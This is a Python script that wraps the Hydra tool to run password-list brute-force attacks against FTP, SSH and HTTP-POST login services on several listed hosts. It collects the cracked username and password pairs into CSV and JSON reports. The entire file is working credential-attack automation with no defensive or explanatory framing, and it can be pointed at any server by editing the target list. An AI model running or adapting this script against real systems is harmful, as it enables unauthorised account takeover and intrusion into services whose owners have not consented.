import subprocess
import csv
import json
from pathlib import Path

# -----------------------
# Configuration
# -----------------------

# List of targets and protocols
targets = [
    {"host": "test.rebex.net", "protocol": "FTP", "port": "21"},
    {"host": "sftp-demo.rebex.net", "protocol": "SSH", "port": "22"},
    {"host": "httpbin.org", "protocol": "HTTP-POST", "port": "80"}  # example HTTP login
]

username = "demo"
password_list = r"C:\Users\HP\Desktop\AiHacker\Tools\hydra_passlist.txt"
report_dir = Path(r"C:\Users\HP\Desktop\AiHacker\report")
report_dir.mkdir(exist_ok=True)

output_csv = report_dir / "hydra_results.csv"
output_json = report_dir / "hydra_results.json"

hydra_results = []

# -----------------------
# Function to run Hydra scan
# -----------------------
def run_hydra(target):
    host = target["host"]
    proto = target["protocol"]
    port = target.get("port", "")
    
    if proto.upper() == "FTP":
        cmd = ["hydra", "-l", username, "-P", password_list, f"ftp://{host}:{port}", "-t", "4"]
    elif proto.upper() == "SSH":
        cmd = ["hydra", "-l", username, "-P", password_list, f"ssh://{host}:{port}", "-t", "4"]
    elif proto.upper() == "HTTP-POST":
        # Example HTTP form: user=demo&pass=PASSWORD
        cmd = [
            "hydra", "-l", username, "-P", password_list,
            f"http-post-form://{host}/post:username=^USER^&password=^PASS^:Invalid login", "-t", "4"
        ]
    else:
        print(f"[-] Unsupported protocol: {proto}")
        return

    print(f"[*] Running Hydra on {host} ({proto})...")
    result = subprocess.run(cmd, capture_output=True, text=True)

    # Save raw output for reference
    raw_file = report_dir / f"hydra_raw_{host}_{proto}.txt"
    with open(raw_file, "w", encoding="utf-8") as f:
        f.write(result.stdout)

    # Parse results
    for line in result.stdout.splitlines():
        line = line.strip()
        if "login:" in line and "password:" in line:
            parts = line.split()
            try:
                login_index = parts.index("login:") + 1
                pass_index = parts.index("password:") + 1
                hydra_results.append({
                    "target": host,
                    "protocol": proto,
                    "login": parts[login_index],
                    "password": parts[pass_index]
                })
            except ValueError:
                continue

# -----------------------
# Run scans for all targets
# -----------------------
for t in targets:
    run_hydra(t)

# -----------------------
# Save results
# -----------------------
if hydra_results:
    # CSV
    with open(output_csv, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(f, fieldnames=["target", "protocol", "login", "password"])
        writer.writeheader()
        writer.writerows(hydra_results)

    # JSON
    with open(output_json, "w", encoding="utf-8") as f:
        json.dump(hydra_results, f, indent=4)

    print(f"[+] Hydra results saved to {output_csv} and {output_json}")
else:
    print("[*] No valid login found.")
